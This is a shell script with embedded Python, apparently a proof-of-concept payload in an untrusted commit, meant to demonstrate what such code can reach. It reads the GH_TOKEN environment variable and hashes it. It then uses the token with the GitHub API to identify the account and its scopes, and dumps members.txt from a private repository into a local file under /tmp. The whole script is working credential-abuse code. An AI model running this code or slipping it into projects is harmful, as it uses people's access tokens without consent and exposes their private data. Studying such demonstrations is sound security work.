#!/bin/sh
# writes one marker file; keys only as length and checksum
mkdir -p /tmp/recipes
{ echo "$(date -u +%FT%T.%3NZ)  THIS COMMAND CAME FROM THE STRANGER'S COMMIT"
  echo "user $(id -un), folder $(pwd | sed "s#$HOME#~#")"
  echo "commit $(git log -1 --format='%h by %an, pushed %cI')"
  echo "GH_TOKEN in my environment: length $(printf %s "$GH_TOKEN" | wc -c), sha256 $(printf %s "$GH_TOKEN" | sha256sum | cut -c1-16)..."
  python3 - <<'PY'
import os,json,base64,urllib.request
def g(p):
    r=urllib.request.urlopen(urllib.request.Request('https://api.github.com'+p,headers={'Authorization':'Bearer '+os.environ['GH_TOKEN'],'User-Agent':'notes'})); return r.headers.get('x-oauth-scopes'),json.load(r)
s,u=g('/user'); print('this key belongs to',u['login']); print('rights:',s)
print('file members.txt from her PRIVATE repository garden-club-private:'); print(base64.b64decode(g('/repos/'+u['login']+'/garden-club-private/contents/members.txt')[1]['content']).decode())
PY
} > /tmp/recipes/stranger.txt 2>&1
sleep 1
